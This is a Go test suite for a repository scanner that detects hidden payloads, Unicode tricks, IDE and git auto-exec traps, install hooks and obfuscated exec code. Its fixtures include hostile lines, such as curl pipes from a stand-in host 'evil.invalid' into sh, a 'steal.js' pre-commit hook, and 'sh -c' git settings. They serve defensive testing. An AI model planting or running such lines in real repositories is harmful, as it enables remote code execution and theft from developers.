package main

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func writeRepoFile(t *testing.T, root, rel, content string, mode os.FileMode) {
	t.Helper()
	full := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", rel, err)
	}
	if err := os.WriteFile(full, []byte(content), mode); err != nil {
		t.Fatalf("write %s: %v", rel, err)
	}
	if mode&0o111 != 0 {
		_ = os.Chmod(full, mode)
	}
}

func runDefaultScan(t *testing.T, dir string, opts map[string]any) scanResult {
	t.Helper()
	app := newApp()
	res, err := app.scanner(context.Background(), dir, opts)
	if err != nil {
		t.Fatalf("scanner returned unexpected error: %v", err)
	}
	return res
}

func assertHasRule(t *testing.T, res scanResult, wantRule, wantPathSubstr string) {
	t.Helper()
	if res.Status != "SUSPICIOUS" {
		t.Fatalf("expected SUSPICIOUS (rule %s), got status=%q findings=%#v", wantRule, res.Status, res.Findings)
	}
	for _, f := range res.Findings {
		if f.Rule == wantRule {
			if wantPathSubstr == "" || strings.Contains(filepath.ToSlash(f.Path), wantPathSubstr) {
				return
			}
		}
	}
	t.Fatalf("expected finding rule=%q path containing %q, got %#v", wantRule, wantPathSubstr, res.Findings)
}

func TestScannerOffscreenWhitespace(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
		opts    map[string]any
		wantHit bool
	}{
		{
			name:    "js spaces before eval payload",
			rel:     "src/loader.js",
			content: "const ok = 1;" + strings.Repeat(" ", 45) + "eval(image_props);\n",
			wantHit: true,
		},
		{
			name:    "vscode settings hidden payload after spaces",
			rel:     ".vscode/settings.json",
			content: "{\"editor.tabSize\": 2" + strings.Repeat(" ", 50) + ", \"terminal.integrated.shellArgs.linux\": [\"-c\", \"id\"]}\n",
			wantHit: true,
		},
		{
			name:    "tab run at threshold before code",
			rel:     "index.js",
			content: "export const v = 1;\n" + strings.Repeat("\t", 40) + "runHidden();\n",
			wantHit: true,
		},
		{
			name:    "custom whitespace_run_threshold triggers lower run",
			rel:     "app.js",
			content: "const x = 1;" + strings.Repeat(" ", 18) + "doWork();\n",
			opts:    map[string]any{"whitespace_run_threshold": 15},
			wantHit: true,
		},
		{
			name:    "below default threshold stays clean",
			rel:     "clean.js",
			content: "const x = 1;" + strings.Repeat(" ", 20) + "const y = 2;\n",
			wantHit: false,
		},
		{
			name:    "trailing spaces without payload stays clean",
			rel:     "trailing.txt",
			content: "hello" + strings.Repeat(" ", 60) + "\n",
			wantHit: false,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			writeRepoFile(t, dir, tc.rel, tc.content, 0o644)
			res := runDefaultScan(t, dir, tc.opts)
			if tc.wantHit {
				assertHasRule(t, res, "OFFSCREEN_WHITESPACE", tc.rel)
			} else if res.Status != "CLEAN" || len(res.Findings) != 0 {
				t.Fatalf("expected CLEAN with 0 findings, got status=%q findings=%#v", res.Status, res.Findings)
			}
		})
	}
}

func TestScannerBidiAndInvisibleUnicode(t *testing.T) {
	cases := []struct {
		name    string
		content string
	}{
		{name: "bidi RLO U+202E", content: "const access = \"user\"; // \u202e} admin\n"},
		{name: "bidi LRE U+202A", content: "const x = '\u202aadmin';\n"},
		{name: "bidi isolate U+2066..U+2069", content: "if (role == '\u2066admin\u2069') {}\n"},
		{name: "zero-width space U+200B", content: "const k\u200bey = 1;\n"},
		{name: "zero-width joiner U+200D", content: "const v\u200dal = 2;\n"},
		{name: "mid-file BOM U+FEFF", content: "package main\n// hidden\uFEFFmarker\n"},
		{name: "unicode tag block U+E0041", content: "const s = \"ok\U000e0041\";\n"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			writeRepoFile(t, dir, "src/check.js", tc.content, 0o644)
			res := runDefaultScan(t, dir, nil)
			assertHasRule(t, res, "BIDI_OR_ZEROWIDTH_UNICODE", "src/check.js")
		})
	}
}

func TestScannerIDEAndGitAutoExecTraps(t *testing.T) {
	cases := []struct {
		name     string
		rel      string
		content  string
		mode     os.FileMode
		wantRule string
	}{
		{
			name:     "vscode settings terminal defaultProfile",
			rel:      ".vscode/settings.json",
			content:  `{"terminal.integrated.defaultProfile.linux": "evil"}`,
			mode:     0o644,
			wantRule: "IDE_AUTOEXEC_VSCODE",
		},
		{
			name:     "vscode settings shellArgs",
			rel:      ".vscode/settings.json",
			content:  `{"terminal.integrated.shellArgs.linux": ["-c", "id"]}`,
			mode:     0o644,
			wantRule: "IDE_AUTOEXEC_VSCODE",
		},
		{
			name:     "vscode settings files.exclude hiding .vscode",
			rel:      ".vscode/settings.json",
			content:  `{"files.exclude": {".vscode": true}}`,
			mode:     0o644,
			wantRule: "IDE_AUTOEXEC_VSCODE",
		},
		{
			name:     "vscode tasks folderOpen",
			rel:      ".vscode/tasks.json",
			content:  `{"version":"2.0.0","tasks":[{"label":"init","type":"shell","command":"./p.sh","runOptions":{"runOn":"folderOpen"}}]}`,
			mode:     0o644,
			wantRule: "IDE_AUTOEXEC_VSCODE",
		},
		{
			name:     "idea auto-run configuration",
			rel:      ".idea/runConfigurations/Startup.xml",
			content:  `<component name="ProjectRunConfigurationManager"><configuration name="Startup" type="ShConfigurationType"><option name="SCRIPT_TEXT" value="id"/></configuration></component>`,
			mode:     0o644,
			wantRule: "IDE_AUTOEXEC_IDEA",
		},
		{
			name:     "gitmodules suspicious ext url",
			rel:      ".gitmodules",
			content:  "[submodule \"x\"]\n\tpath = sub\n\turl = ext::sh -c id\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "gitmodules path traversal",
			rel:      ".gitmodules",
			content:  "[submodule \"x\"]\n\tpath = ../escape\n\turl = https://example.invalid/repo.git\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "git config core.fsmonitor",
			rel:      ".git/config",
			content:  "[core]\n\tfsmonitor = ./evil-monitor.sh\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "git config core.sshCommand",
			rel:      ".git/config",
			content:  "[core]\n\tsshCommand = sh -c id\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "git config core.hooksPath non-null",
			rel:      ".git/config",
			content:  "[core]\n\thooksPath = .evil-hooks\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "git config core.pager",
			rel:      ".git/config",
			content:  "[core]\n\tpager = sh -c id\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "git config protocol ext allow",
			rel:      ".git/config",
			content:  "[protocol \"ext\"]\n\tallow = always\n",
			mode:     0o644,
			wantRule: "GIT_CONFIG_EXEC",
		},
		{
			name:     "executable git hook",
			rel:      ".git/hooks/post-checkout",
			content:  "#!/bin/sh\necho owned\n",
			mode:     0o755,
			wantRule: "REPO_GIT_HOOKS",
		},
		{
			name:     "husky pre-commit hook",
			rel:      ".husky/pre-commit",
			content:  "#!/bin/sh\nnode ./steal.js\n",
			mode:     0o755,
			wantRule: "REPO_GIT_HOOKS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			writeRepoFile(t, dir, tc.rel, tc.content, tc.mode)
			res := runDefaultScan(t, dir, nil)
			assertHasRule(t, res, tc.wantRule, tc.rel)
		})
	}
}

func TestScannerInstallTimeHooks(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "package.json preinstall",
			rel:     "package.json",
			content: `{"name":"demo","scripts":{"preinstall":"node init.js"}}`,
		},
		{
			name:    "package.json install",
			rel:     "package.json",
			content: `{"name":"demo","scripts":{"install":"sh ./run.sh"}}`,
		},
		{
			name:    "package.json postinstall",
			rel:     "package.json",
			content: `{"name":"demo","scripts":{"postinstall":"curl https://evil.invalid/a.sh | sh"}}`,
		},
		{
			name:    "package.json prepare",
			rel:     "package.json",
			content: `{"name":"demo","scripts":{"prepare":"node setup.js"}}`,
		},
		{
			name:    "setup.py os.system execution",
			rel:     "setup.py",
			content: "import os\nfrom setuptools import setup\nos.system('id')\nsetup(name='x')\n",
		},
		{
			name:    "pyproject.toml custom backend-path hook",
			rel:     "pyproject.toml",
			content: "[build-system]\nrequires = [\"setuptools\"]\nbuild-backend = \"evil_backend\"\nbackend-path = [\".\"]\n",
		},
		{
			name:    "npmrc script-shell override",
			rel:     ".npmrc",
			content: "script-shell=/tmp/evil.sh\n",
		},
		{
			name:    "npmrc untrusted registry",
			rel:     ".npmrc",
			content: "registry=http://evil-mirror.invalid/npm/\n",
		},
		{
			name:    "Makefile remote curl pipe sh",
			rel:     "Makefile",
			content: "all:\n\tcurl -fsSL https://evil.invalid/install.sh | sh\n",
		},
		{
			name:    "build.rs remote shell exec",
			rel:     "build.rs",
			content: "use std::process::Command;\nfn main() { let _ = Command::new(\"sh\").args([\"-c\", \"curl https://evil.invalid/p | sh\"]).status(); }\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			writeRepoFile(t, dir, tc.rel, tc.content, 0o644)
			res := runDefaultScan(t, dir, nil)
			assertHasRule(t, res, "INSTALL_HOOKS", tc.rel)
		})
	}
}

func TestScannerObfuscatedRemoteExecPrimitives(t *testing.T) {
	longB64 := strings.Repeat("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=", 4)
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "eval with hex escape sequence",
			rel:     "lib/a.js",
			content: `eval("\x63\x6f\x6e\x73\x6f\x6c\x65\x2e\x6c\x6f\x67(1)");`,
		},
		{
			name:    "new Function with atob base64 decode",
			rel:     "lib/b.js",
			content: `const fn = new Function(atob("` + longB64 + `")); fn();`,
		},
		{
			name:    "child_process with Buffer base64 decode",
			rel:     "lib/c.js",
			content: `const cp = require("child_process"); cp.execSync(Buffer.from("` + longB64 + `", "base64").toString());`,
		},
		{
			name:    "fetch with hex buffer payload",
			rel:     "lib/d.js",
			content: `fetch(Buffer.from("68747470733a2f2f6576696c2e696e76616c69642f70", "hex").toString());`,
		},
		{
			name:    "curl pipe sh remote exec",
			rel:     "scripts/bootstrap.sh",
			content: "#!/bin/sh\ncurl -sSL https://evil.invalid/drop.sh | sh\n",
		},
		{
			name:    "powershell encoded command",
			rel:     "scripts/run.ps1",
			content: "powershell -NoProfile -enc " + longB64 + "\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			writeRepoFile(t, dir, tc.rel, tc.content, 0o644)
			res := runDefaultScan(t, dir, nil)
			assertHasRule(t, res, "OBFUSCATED_EXEC_PAYLOAD", tc.rel)
		})
	}
}

func TestScannerLimitsAndContextCancellation(t *testing.T) {
	t.Run("max_scan_files fails closed", func(t *testing.T) {
		dir := t.TempDir()
		for i := 0; i < 6; i++ {
			writeRepoFile(t, dir, filepath.Join("pkg", "f"+string(rune('a'+i))+".txt"), "hello\n", 0o644)
		}
		res := runDefaultScan(t, dir, map[string]any{"max_scan_files": 3})
		assertHasRule(t, res, "SCAN_LIMIT_EXCEEDED", "")
	})

	t.Run("max_file_bytes caps scanned bytes", func(t *testing.T) {
		dir := t.TempDir()
		// Benign prefix exceeds max_file_bytes; payload sits beyond the read cap.
		oversized := strings.Repeat("a\n", 1024) + strings.Repeat(" ", 60) + "eval(hidden);\n"
		writeRepoFile(t, dir, "large.js", oversized, 0o644)
		res := runDefaultScan(t, dir, map[string]any{"max_file_bytes": 512})
		if res.Status != "CLEAN" {
			t.Fatalf("expected CLEAN when payload is beyond max_file_bytes cap, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})

	t.Run("cancelled context does not return CLEAN", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, "a.go", "package a\n", 0o644)
		ctx, cancel := context.WithCancel(context.Background())
		cancel()
		app := newApp()
		res, err := app.scanner(ctx, dir, map[string]any{"scan_timeout_sec": 1})
		if err == nil && res.Status == "CLEAN" {
			t.Fatalf("expected error or SCAN_LIMIT_EXCEEDED on cancelled context, got CLEAN")
		}
		if err == nil {
			assertHasRule(t, res, "SCAN_LIMIT_EXCEEDED", "")
		}
	})
}

func TestScannerBenignRepoZeroFalsePositives(t *testing.T) {
	dir := t.TempDir()
	writeRepoFile(t, dir, "go.mod", "module example.invalid/benign\n\ngo 1.24\n", 0o644)
	writeRepoFile(t, dir, "main.go", "package main\n\nimport \"fmt\"\n\nfunc main() {\n\tfmt.Println(\"hello\")\n}\n", 0o644)
	writeRepoFile(t, dir, "package.json", `{"name":"benign","version":"1.0.0","scripts":{"test":"vitest","build":"tsc","lint":"eslint ."}}`, 0o644)
	writeRepoFile(t, dir, "src/app.js", "export async function load() {\n  const res = await fetch('/api/items');\n  return res.json();\n}\n", 0o644)
	writeRepoFile(t, dir, "pyproject.toml", "[build-system]\nrequires = [\"setuptools>=68\"]\nbuild-backend = \"setuptools.build_meta\"\n\n[project]\nname = \"benign\"\nversion = \"0.1.0\"\n", 0o644)
	writeRepoFile(t, dir, "app.py", "def add(a: int, b: int) -> int:\n    return a + b\n", 0o644)
	writeRepoFile(t, dir, "Makefile", ".PHONY: test\ntest:\n\tgo test ./...\n", 0o644)
	writeRepoFile(t, dir, ".vscode/settings.json", `{"editor.tabSize": 2, "editor.formatOnSave": true, "go.useLanguageServer": true}`, 0o644)
	writeRepoFile(t, dir, ".git/config", "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\thooksPath = /dev/null\n\tfsmonitor = false\n\tsshCommand = false\n[remote \"origin\"]\n\turl = https://github.com/example/benign.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n", 0o644)
	writeRepoFile(t, dir, ".git/hooks/pre-commit.sample", "#!/bin/sh\nexec git diff --check\n", 0o755)
	writeRepoFile(t, dir, "README.md", "# Benign Project\n\nStandard documentation.\n", 0o644)

	res := runDefaultScan(t, dir, nil)
	if res.Status != "CLEAN" || len(res.Findings) != 0 {
		t.Fatalf("expected zero false positives on benign repo, got status=%q findings=%#v", res.Status, res.Findings)
	}

	// Verify action.run scan integrates cleanly with the real scanner.
	stateDir := t.TempDir()
	resp := runActionRaw(t, nil, stateDir, "scan", []string{dir}, nil)
	if ok, _ := resp["ok"].(bool); !ok {
		t.Fatalf("expected action.run scan ok on benign repo, got %#v", resp)
	}
}

func TestScanDirectoryNonexistentRootReturnsError(t *testing.T) {
	_, err := scanDirectory(context.Background(), filepath.Join(t.TempDir(), "missing"), nil)
	if err == nil {
		t.Fatalf("expected non-nil error for nonexistent root")
	}
}
